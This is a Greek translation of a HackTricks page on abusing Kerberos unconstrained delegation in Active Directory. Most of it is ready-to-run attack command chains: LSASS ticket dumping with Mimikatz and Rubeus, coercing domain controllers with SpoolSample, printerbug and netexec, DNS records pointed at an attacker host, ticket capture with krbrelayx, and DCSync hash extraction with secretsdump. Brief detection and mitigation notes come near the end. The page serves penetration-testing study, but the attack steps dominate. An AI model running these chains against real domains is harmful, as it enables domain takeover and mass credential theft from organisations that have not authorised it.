# <span class="translation-source-anchor" id="unconstrained-delegation"></span>Απεριόριστη ανάθεση

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="unconstrained-delegation-1"></span>Μη περιορισμένη ανάθεση

Πρόκειται για μια δυνατότητα που ένας Διαχειριστής Τομέα μπορεί να ορίσει για οποιονδήποτε **Υπολογιστή** εντός του τομέα. Έπειτα, κάθε φορά που ένας **χρήστης συνδέεται** στον Υπολογιστή, ένα **αντίγραφο του TGT** αυτού του χρήστη θα **αποστέλλεται μέσα στο TGS** που παρέχεται από τον DC **και θα αποθηκεύεται στη μνήμη του LSASS**. Έτσι, αν έχετε δικαιώματα διαχειριστή στο μηχάνημα, θα μπορείτε να **εξαγάγετε τα εισιτήρια και να υποδυθείτε τους χρήστες** σε οποιοδήποτε μηχάνημα.

Επομένως, αν ένας διαχειριστής τομέα συνδεθεί σε έναν Υπολογιστή με ενεργοποιημένη τη δυνατότητα «Μη περιορισμένη ανάθεση» και έχετε δικαιώματα τοπικού διαχειριστή σε αυτό το μηχάνημα, θα μπορείτε να εξαγάγετε το εισιτήριο και να υποδυθείτε τον Διαχειριστή Τομέα οπουδήποτε (κλιμάκωση δικαιωμάτων στον τομέα).

Μπορείτε να **εντοπίσετε αντικείμενα Υπολογιστή με αυτό το χαρακτηριστικό** ελέγχοντας αν το χαρακτηριστικό [userAccountControl](<https://msdn.microsoft.com/en-us/library/ms680832(v=vs.85).aspx>) περιέχει το [ADS_UF_TRUSTED_FOR_DELEGATION](<https://msdn.microsoft.com/en-us/library/aa772300(v=vs.85).aspx>). Μπορείτε να το κάνετε αυτό με ένα φίλτρο LDAP ‘(userAccountControl:1.2.840.113556.1.4.803:=524288)’, το οποίο χρησιμοποιεί και το powerview:

```bash
# List unconstrained computers
## Powerview
## A DCs always appear and might be useful to attack a DC from another compromised DC from a different domain (coercing the other DC to authenticate to it)
Get-DomainComputer –Unconstrained –Properties name
Get-DomainUser -LdapFilter '(userAccountControl:1.2.840.113556.1.4.803:=524288)'

## ADSearch
ADSearch.exe --search "(&(objectCategory=computer)(userAccountControl:1.2.840.113556.1.4.803:=524288))" --attributes samaccountname,dnshostname,operatingsystem

# Export tickets with Mimikatz
## Access LSASS memory
privilege::debug
sekurlsa::tickets /export #Recommended way
kerberos::list /export #Another way

# Monitor logins and export new tickets
## Doens't access LSASS memory directly, but uses Windows APIs
Rubeus.exe dump
Rubeus.exe monitor /interval:10 [/filteruser:<username>] #Check every 10s for new TGTs
```

Φορτώστε το εισιτήριο του Administrator (ή του χρήστη-θύματος) στη μνήμη με το **Mimikatz** ή το **Rubeus για** [**μεταβίβαση εισιτηρίου**](pass-the-ticket.md).\
Περισσότερες πληροφορίες: [https://www.harmj0y.net/blog/activedirectory/s4u2pwnage/](https://www.harmj0y.net/blog/activedirectory/s4u2pwnage/)<sup>[[2]](#references)</sup>\
[**Περισσότερες πληροφορίες σχετικά με τη μη περιορισμένη ανάθεση στο ired.team.**](https://ired.team/offensive-security-experiments/active-directory-kerberos-abuse/domain-compromise-via-unrestricted-kerberos-delegation)<sup>[[2]](#references)[[3]](#references)</sup>

### <span class="translation-source-anchor" id="force-authentication"></span>**Εξαναγκασμός ελέγχου ταυτότητας**

Αν ένας εισβολέας καταφέρει να **παραβιάσει έναν υπολογιστή που επιτρέπεται να χρησιμοποιεί «Μη περιορισμένη ανάθεση»**, θα μπορούσε να **παραπλανήσει** έναν **διακομιστή εκτύπωσης** ώστε να **συνδεθεί αυτόματα** σε αυτόν, **αποθηκεύοντας ένα TGT** στη μνήμη του διακομιστή.\
Στη συνέχεια, ο εισβολέας θα μπορούσε να εκτελέσει μια **επίθεση μεταβίβασης εισιτηρίου για να υποδυθεί** τον λογαριασμό υπολογιστή του διακομιστή εκτύπωσης.

Για να κάνετε έναν διακομιστή εκτύπωσης να συνδεθεί σε οποιοδήποτε μηχάνημα, μπορείτε να χρησιμοποιήσετε το [**SpoolSample**](https://github.com/leechristensen/SpoolSample):

```bash
.\SpoolSample.exe <printmachine> <unconstrinedmachine>
```

Αν το TGT προέρχεται από ελεγκτή τομέα, θα μπορούσατε να εκτελέσετε μια [**επίθεση DCSync**](acl-persistence-abuse/index.html#dcsync) και να αποκτήσετε όλα τα hash από τον DC.\
[**Περισσότερες πληροφορίες για αυτή την επίθεση στο ired.team.**](https://ired.team/offensive-security-experiments/active-directory-kerberos-abuse/domain-compromise-via-dc-print-server-and-kerberos-delegation)<sup>[[10]](#references)</sup>

Δείτε εδώ άλλους τρόπους για να **εξαναγκάσετε τον έλεγχο ταυτότητας:**


{{#ref}}
printers-spooler-service-abuse.md
{{#endref}}

Λειτουργεί επίσης οποιοσδήποτε άλλος μηχανισμός εξαναγκασμού που κάνει το θύμα να πραγματοποιήσει έλεγχο ταυτότητας μέσω **Kerberos** στον υπολογιστή σας με μη περιορισμένη ανάθεση. Σε σύγχρονα περιβάλλοντα, αυτό συχνά σημαίνει αντικατάσταση της κλασικής ροής PrinterBug με **PetitPotam**, **DFSCoerce**, **ShadowCoerce**, **MS-EVEN** ή εξαναγκασμό μέσω **WebClient/WebDAV**, ανάλογα με το ποια διεπαφή RPC είναι προσβάσιμη.

### <span class="translation-source-anchor" id="abusing-a-userservice-account-with-unconstrained-delegation"></span>Κατάχρηση λογαριασμού χρήστη/υπηρεσίας με μη περιορισμένη ανάθεση

Η μη περιορισμένη ανάθεση **δεν περιορίζεται στα αντικείμενα υπολογιστή**. Ένας **λογαριασμός χρήστη/υπηρεσίας** μπορεί επίσης να ρυθμιστεί με το χαρακτηριστικό `TRUSTED_FOR_DELEGATION`. Σε αυτό το σενάριο, η πρακτική προϋπόθεση είναι ο λογαριασμός να λαμβάνει εισιτήρια υπηρεσίας Kerberos για ένα **SPN που του ανήκει**.

Αυτό οδηγεί σε 2 πολύ συνηθισμένες επιθετικές διαδρομές:

1. Παραβιάζετε τον κωδικό πρόσβασης/hash του λογαριασμού χρήστη **με μη περιορισμένη ανάθεση** και, στη συνέχεια, **προσθέτετε ένα SPN** στον ίδιο λογαριασμό.
2. Ο λογαριασμός έχει ήδη ένα ή περισσότερα SPN, αλλά ένα από αυτά παραπέμπει σε **παρωχημένο/καταργημένο όνομα κεντρικού υπολογιστή**· αρκεί να δημιουργήσετε ξανά την εγγραφή **DNS A** που λείπει για να παραβιάσετε τη ροή ελέγχου ταυτότητας, χωρίς να τροποποιήσετε το σύνολο SPN.<sup>[[8]](#references)</sup>

Ελάχιστη ροή εργασιών σε Linux:

```bash
# 1) Find unconstrained-delegation users and their SPNs
Get-DomainUser -LdapFilter '(userAccountControl:1.2.840.113556.1.4.803:=524288)' -Properties serviceprincipalname | ? {$_.serviceprincipalname}
findDelegation.py -target-domain <DOMAIN_FQDN> <DOMAIN>/<USER>:'<PASS>'

# 2) If needed, add a listener SPN to the compromised unconstrained user
python3 addspn.py -u '<DOMAIN>\\svc_kud' -p '<PASS>' \
  -s 'HOST/kud-listener.<DOMAIN_FQDN>' --target-type samname <DC_IP>

# 3) Make the hostname resolve to your attacker box
python3 dnstool.py -u '<DOMAIN>\\svc_kud' -p '<PASS>' \
  -r 'kud-listener.<DOMAIN_FQDN>' -a add -t A -d <ATTACKER_IP> <DC_IP>

# 4) Start krbrelayx with the unconstrained user's Kerberos material
#    For user accounts, the salt is usually UPPERCASE_REALM + samAccountName
python3 krbrelayx.py --krbsalt '<DOMAIN_FQDN_UPPERCASE>svc_kud' --krbpass '<PASS>' -dc-ip <DC_IP>

# 5) Coerce the DC/target server to authenticate to the SPN you own
python3 printerbug.py '<DOMAIN>/svc_kud:<PASS>'@<DC_FQDN> kud-listener.<DOMAIN_FQDN>
# Or swap the coercion primitive for PetitPotam / DFSCoerce / Coercer if needed

# 6) Reuse the captured ccache for DCSync or lateral movement
KRB5CCNAME=DC1\\$@<DOMAIN_FQDN>_krbtgt@<DOMAIN_FQDN>.ccache \
  secretsdump.py -k -no-pass -just-dc <DOMAIN_FQDN>/ -dc-ip <DC_IP>
```

Notes:

- Αυτό είναι ιδιαίτερα χρήσιμο όταν η αρχή ασφαλείας με μη περιορισμένη ανάθεση είναι ένας **λογαριασμός υπηρεσίας** και διαθέτετε μόνο τα διαπιστευτήριά του, όχι δυνατότητα εκτέλεσης κώδικα σε συνδεδεμένο κεντρικό υπολογιστή.
- Αν ο χρήστης-στόχος έχει ήδη ένα **παρωχημένο SPN**, η δημιουργία της αντίστοιχης **εγγραφής DNS** μπορεί να προκαλέσει λιγότερο θόρυβο από την εγγραφή νέου SPN στο AD.
- Πρόσφατες τεχνικές επίθεσης με επίκεντρο το Linux χρησιμοποιούν τα `addspn.py`, `dnstool.py`, `krbrelayx.py` και ένα μέσο εξαναγκασμού ελέγχου ταυτότητας· δεν χρειάζεται να χρησιμοποιήσετε υπολογιστή με Windows για να ολοκληρώσετε την αλυσίδα.

### <span class="translation-source-anchor" id="abusing-unconstrained-delegation-with-an-attacker-created-computer"></span>Κατάχρηση της μη περιορισμένης ανάθεσης με υπολογιστή που δημιουργήθηκε από τον εισβολέα

Οι σύγχρονοι τομείς συχνά έχουν ενεργοποιημένο το `MachineAccountQuota > 0` (προεπιλογή: 10), επιτρέποντας σε οποιαδήποτε αρχή ασφαλείας με έλεγχο ταυτότητας να δημιουργήσει έως και N αντικείμενα υπολογιστή. Αν διαθέτετε επίσης το δικαίωμα διακριτικού `SeEnableDelegationPrivilege` (ή ισοδύναμα δικαιώματα), μπορείτε να ορίσετε τον υπολογιστή που μόλις δημιουργήσατε ως έμπιστο για μη περιορισμένη ανάθεση και να συλλέξετε εισερχόμενα TGT από προνομιούχα συστήματα.<sup>[[1]](#references)</sup>

Γενική ροή:

1) Δημιουργήστε έναν υπολογιστή που ελέγχετε

```bash
# Impacket addcomputer.py (any authenticated user if MachineAccountQuota > 0)
addcomputer.py -computer-name <FAKEHOST> -computer-pass '<Strong.Passw0rd>' -dc-ip <DC_IP> <DOMAIN>/<USER>:'<PASS>'
```

2) Κάντε το ψεύτικο όνομα κεντρικού υπολογιστή προσβάσιμο μέσω επίλυσης ονομάτων εντός του τομέα

```bash
# krbrelayx dnstool.py - add an A record for the host FQDN to point to your listener IP
python3 dnstool.py -u '<DOMAIN>\\<FAKEHOST>$' -p '<Strong.Passw0rd>' \
  --action add --record <FAKEHOST>.<DOMAIN_FQDN> --type A --data <ATTACKER_IP> \
  -dns-ip <DC_IP> <DC_FQDN>
```

3) Ενεργοποιήστε τη μη περιορισμένη ανάθεση στον υπολογιστή που ελέγχει ο εισβολέας

```bash
# Requires SeEnableDelegationPrivilege (commonly held by domain admins or delegated admins)
# BloodyAD example
bloodyAD -d <DOMAIN_FQDN> -u <USER> -p '<PASS>' --host <DC_FQDN> add uac '<FAKEHOST>$' -f TRUSTED_FOR_DELEGATION
```

Γιατί λειτουργεί: με τη μη περιορισμένη ανάθεση, η LSA σε έναν υπολογιστή με ενεργοποιημένη την ανάθεση αποθηκεύει προσωρινά τα εισερχόμενα TGT. Αν ξεγελάσετε έναν DC ή έναν προνομιούχο διακομιστή ώστε να πραγματοποιήσει έλεγχο ταυτότητας στον ψεύτικο υπολογιστή σας, το TGT του μηχανήματός του θα αποθηκευτεί και θα μπορεί να εξαχθεί.

4) Εκκινήστε το krbrelayx σε λειτουργία εξαγωγής και προετοιμάστε τα δεδομένα Kerberos

```bash
# Older labs often use RC4/NT hashes, but modern domains frequently negotiate AES for machine accounts.
# Prefer supplying the AES key directly, or derive it from the known password+salt if needed.
python3 krbrelayx.py --aesKey <AES256_KEY> -dc-ip <DC_IP>

# Alternative if you know the password and correct Kerberos salt:
python3 krbrelayx.py --krbpass '<Strong.Passw0rd>' --krbsalt '<CASE_SENSITIVE_SALT>' -dc-ip <DC_IP>
```

5) Εξαναγκάστε τον DC/τους διακομιστές να πραγματοποιήσουν έλεγχο ταυτότητας στον ψεύτικο υπολογιστή σας

```bash
# netexec (CME fork) coerce_plus module supports multiple coercion vectors
# Common options: METHOD=PrinterBug|PetitPotam|DFSCoerce|MSEven
netexec smb <DC_FQDN> -u '<FAKEHOST>$' -p '<Strong.Passw0rd>' -M coerce_plus -o LISTENER=<FAKEHOST>.<DOMAIN_FQDN> METHOD=PrinterBug
```

Το krbrelayx θα αποθηκεύσει αρχεία ccache όταν ένας υπολογιστής πραγματοποιήσει έλεγχο ταυτότητας, για παράδειγμα:

```
Got ticket for DC1$@DOMAIN.TLD [krbtgt@DOMAIN.TLD]
Saving ticket in DC1$@DOMAIN.TLD_krbtgt@DOMAIN.TLD.ccache
```

6) Χρησιμοποιήστε το καταγεγραμμένο TGT του μηχανήματος DC για να εκτελέσετε DCSync

```bash
# Create a krb5.conf for the realm (netexec helper)
netexec smb <DC_FQDN> --generate-krb5-file krb5.conf
sudo tee /etc/krb5.conf < krb5.conf

# Use the saved ccache to DCSync (netexec helper)
KRB5CCNAME=DC1$@DOMAIN.TLD_krbtgt@DOMAIN.TLD.ccache \
  netexec smb <DC_FQDN> --use-kcache --ntds

# Alternatively with Impacket (Kerberos from ccache)
KRB5CCNAME=DC1$@DOMAIN.TLD_krbtgt@DOMAIN.TLD.ccache \
  secretsdump.py -just-dc -k -no-pass <DOMAIN>/ -dc-ip <DC_IP>
```

Σημειώσεις και απαιτήσεις:

- Το `MachineAccountQuota > 0` επιτρέπει τη δημιουργία υπολογιστών χωρίς προνόμια· διαφορετικά χρειάζεστε ρητά δικαιώματα.
- Για να ορίσετε το `TRUSTED_FOR_DELEGATION` σε έναν υπολογιστή, απαιτείται το `SeEnableDelegationPrivilege` (ή δικαιώματα διαχειριστή τομέα).
- Βεβαιωθείτε ότι το όνομα του ψεύτικου υπολογιστή επιλύεται (εγγραφή DNS A), ώστε ο DC να μπορεί να τον προσεγγίσει μέσω FQDN.
- Ο εξαναγκασμός απαιτεί ένα λειτουργικό μέσο (PrinterBug/MS-RPRN, EFSRPC/PetitPotam, DFSCoerce, MS-EVEN κ.λπ.). Αν είναι δυνατόν, απενεργοποιήστε αυτά τα μέσα στους DC.
- Αν ο λογαριασμός του θύματος έχει επισημανθεί ως **«Ο λογαριασμός είναι ευαίσθητος και δεν μπορεί να ανατεθεί»** ή είναι μέλος των **Προστατευμένων χρηστών**, το προωθημένο TGT δεν θα συμπεριληφθεί στο δελτίο υπηρεσίας, επομένως αυτή η αλυσίδα δεν θα αποδώσει επαναχρησιμοποιήσιμο TGT.<sup>[[9]](#references)</sup>
- Αν το **Credential Guard** είναι ενεργοποιημένο στον client/server που εκτελεί τον έλεγχο ταυτότητας, τα Windows αποκλείουν την **μη περιορισμένη εκχώρηση Kerberos**, κάτι που μπορεί να προκαλέσει αποτυχία διαδρομών εξαναγκασμού που διαφορετικά θα ήταν έγκυρες, από την οπτική γωνία του χειριστή.

Ιδέες για εντοπισμό και ενίσχυση της ασφάλειας:

- Ενεργοποιήστε ειδοποίηση για το Event ID 4741 (δημιουργία λογαριασμού υπολογιστή) και τα 4742/4738 (αλλαγή λογαριασμού υπολογιστή/χρήστη), όταν έχει οριστεί το UAC `TRUSTED_FOR_DELEGATION`.
- Παρακολουθείτε για ασυνήθιστες προσθήκες εγγραφών DNS A στη ζώνη του τομέα.
- Παρακολουθείτε για αιχμές στα 4768/4769 από μη αναμενόμενους κεντρικούς υπολογιστές και για ελέγχους ταυτότητας DC προς κεντρικούς υπολογιστές που δεν είναι DC.
- Περιορίστε το `SeEnableDelegationPrivilege` στο απολύτως απαραίτητο σύνολο, ορίστε `MachineAccountQuota=0` όπου είναι εφικτό και απενεργοποιήστε το Print Spooler στους DC. Επιβάλετε υπογραφή LDAP και σύνδεση καναλιού.

### <span class="translation-source-anchor" id="mitigation"></span>Μετριασμός κινδύνου

- Περιορίστε τις συνδέσεις DA/Admin σε συγκεκριμένες υπηρεσίες
- Ορίστε την επιλογή «Ο λογαριασμός είναι ευαίσθητος και δεν μπορεί να εκχωρηθεί» για προνομιούχους λογαριασμούς.

## <span class="translation-source-anchor" id="references"></span>Πηγές

- [1] [HTB: Delegate — διαπιστευτήρια SYSVOL → στοχευμένο Kerberoast → μη περιορισμένη εκχώρηση → DCSync προς DA](https://0xdf.gitlab.io/2025/09/12/htb-delegate.html)
- [2] [harmj0y – S4U2Pwnage](https://www.harmj0y.net/blog/activedirectory/s4u2pwnage/)
- [3] [ired.team – Παραβίαση τομέα μέσω μη περιορισμένης εκχώρησης](https://ired.team/offensive-security-experiments/active-directory-kerberos-abuse/domain-compromise-via-unrestricted-kerberos-delegation)
- [4] [krbrelayx](https://github.com/dirkjanm/krbrelayx)
- [5] [Impacket addcomputer.py](https://github.com/fortra/impacket)
- [6] [BloodyAD](https://github.com/CravateRouge/bloodyAD)
- [7] [netexec (fork του CME)](https://github.com/Pennyw0rth/NetExec)
- [8] [Praetorian – Μη περιορισμένη εκχώρηση στο Active Directory](https://www.praetorian.com/blog/unconstrained-delegation-active-directory/)
- [9] [Microsoft Learn – Ομάδα ασφαλείας Protected Users](https://learn.microsoft.com/en-us/windows-server/security/credentials-protection-and-management/protected-users-security-group)
- [10] [ired.team – Παραβίαση τομέα μέσω διακομιστή εκτύπωσης DC και εκχώρησης Kerberos](https://ired.team/offensive-security-experiments/active-directory-kerberos-abuse/domain-compromise-via-dc-print-server-and-kerberos-delegation)

{{#include ../../banners/hacktricks-training.md}}
